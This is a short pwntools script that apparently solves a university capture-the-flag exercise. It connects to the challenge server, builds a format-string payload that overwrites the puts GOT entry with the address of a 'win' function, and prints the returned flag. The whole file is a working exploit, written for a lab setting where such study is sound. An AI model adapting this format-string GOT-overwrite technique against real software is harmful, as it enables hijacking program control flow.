from pwn import *

def main():
    # --- SETUP ---
    # Path to your local copy of the binary (needed to get symbols like 'win' and 'puts')
    exe = './help/calling_functions_again/07_call_functions'
    elf = ELF(exe)

    # --- CONNECTION ---
    host = "mustard.stt.rnl.tecnico.ulisboa.pt"
    port = 25197
    p = remote(host, port)

    # --- EXPLOIT PREPARATION ---
    # 1. Get the address of the 'win' function from the binary symbols
    win_addr = elf.symbols['win']

    # 2. Get the address of the 'puts' entry in the Global Offset Table (GOT)
    puts_got = elf.got['puts']

    log.info(f"Win Address: {hex(win_addr)}") # 0x8049216
    log.info(f"Puts GOT Address: {hex(puts_got)}") # 0x804c018

    # 3. Set the offset
    # Validated as 7 in your previous manual test
    offset = 7

    # --- PAYLOAD GENERATION ---
    payload = fmtstr_payload(offset, {puts_got: win_addr})
    log.info(f"payload: {payload}")

    # --- ATTACK ---
    log.info("Sending payload to server...")
    p.sendline(payload)

    # 4. Receive and print the response (the flag)
    # recvall() grabs everything the server sends back until it closes the connection.
    output = p.recvall().decode(errors='ignore')
    print("\n--- Server Output ---")
    print(output)

if __name__ == "__main__":
    main()

